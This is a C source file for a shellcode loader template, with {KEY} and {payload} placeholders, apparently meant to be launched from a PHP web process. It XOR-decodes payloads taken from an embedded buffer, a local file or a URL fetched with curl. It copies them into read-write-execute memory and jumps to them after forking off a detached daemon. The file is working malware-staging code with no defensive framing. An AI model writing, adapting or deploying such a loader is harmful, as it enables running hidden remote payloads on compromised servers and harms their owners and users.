#include <stdio.h>
#include <stdlib.h>
#include <string.h>
#include <sys/mman.h>
#include <unistd.h>
#include "curl_util.h"

void decode(void *buf, size_t size, int key) {
    for (size_t i = 0; i < size; i++) {
        ((char *)buf)[i] ^= key;
    }
}

void print_buffer(void *buf, size_t size) {
    for (size_t i = 0; i < size; i++) {
        printf("%02x ", ((unsigned char *)buf)[i]);
        if ((i + 1) % 16 == 0) {
            printf("\n");
        }
    }
    printf("\n");
}

void daemonize() {
    pid_t pid = fork();
    if (pid < 0) {
        exit(EXIT_FAILURE); // Fork failed
    }
    if (pid > 0) {
        exit(EXIT_SUCCESS); // Direct parent exits immediately, returning control to PHP
    }
    
    // Create a new session ID so the child process becomes the leader
    // of a new process group detached from the web server's terminal context
    if (setsid() < 0) {
        exit(EXIT_FAILURE);
    }
    
    // Optional: Close standard file descriptors inherited from PHP 
    // so PHP doesn't hang waiting for the pipes to close
    close(STDIN_FILENO);
    close(STDOUT_FILENO);
    close(STDERR_FILENO);
}


void run_execute(unsigned char *payload, size_t payload_len) {
    daemonize();
    long page_size = sysconf(_SC_PAGESIZE);
    long aligned_size = ((payload_len + page_size - 1) / page_size) * page_size;
    void *exec_mem = aligned_alloc(page_size, aligned_size);
    if (!exec_mem) {
        perror("aligned_alloc");
        return;
    }
    memcpy(exec_mem, payload, payload_len);
    if (mprotect(exec_mem, aligned_size, PROT_READ| PROT_WRITE| PROT_EXEC) != 0) {
        perror("mprotect");
        free(exec_mem);
        return;
    }
    int (*func)() = (int(*)())exec_mem;
    func();
    free(exec_mem);

}

void decode_rolling_xor(void * buf, size_t size, unsigned char initial_key) {
    unsigned char current_key = initial_key;
    unsigned char* data = (unsigned char*)buf;
    
    for (unsigned int i = 0; i < size; i++) {
        unsigned char next_key = data[i];
        data[i] = data[i] ^ current_key ^ (unsigned char)(i & 0xFF);       
        current_key = next_key;
    }
}

void run_curl(char *url) {
    daemonize();
    struct MemoryStruct chunk;
    int key =atoi("{KEY}");
    curl_load_memory(url, &chunk);
    void *exec_mem = mmap(NULL, chunk.size, PROT_READ|PROT_WRITE|PROT_EXEC,
                      MAP_ANON|MAP_PRIVATE, -1, 0);
    memcpy(exec_mem, chunk.memory, chunk.size);
    decode(exec_mem, chunk.size, key);
    int (*func)() = (int(*)())exec_mem;
    func();
    curl_cleanup(&chunk);
    munmap(exec_mem, chunk.size);
}

void run_file(char * filename) {
    daemonize();
    FILE * file = fopen(filename, "rb");
    if (!file) {
        perror("fopen");
        return; 
    }
    fseek(file, 0, SEEK_END);
    size_t size = ftell(file);
    fseek(file, 0, SEEK_SET);
    void *exec_mem = mmap(NULL, size, PROT_READ|PROT_WRITE|PROT_EXEC,
                          MAP_ANON|MAP_PRIVATE, -1, 0);
    if (fread(exec_mem, 1, size, file) != size) {
        perror("fread");
        fclose(file);
        munmap(exec_mem, size);
        return;
    }
    decode(exec_mem, size, atoi("{KEY}"));
    fclose(file); 
    int (*func)() = (int(*)())exec_mem;
    func();
    munmap(exec_mem, size);
}

void run_encoded_buffer() {    
    {payload}
    decode_rolling_xor(payload, payload_len, initial_key);
    print_buffer(payload, payload_len);
    run_execute(payload, payload_len);

}

int main (int argc, char *argv[])
{
    if (argc < 2) {
        run_encoded_buffer();
    }
    else if (strstr(argv[1], "http")) {
        int index = strstr(argv[1], "http") - argv[1];
        if (index ==0) {
            run_curl(argv[1]);  
        }
        else {
            printf("Invalid URL\n");
            return 1;
        }
    }
    else {
        run_file(argv[1]);
    }
    return 0;
}

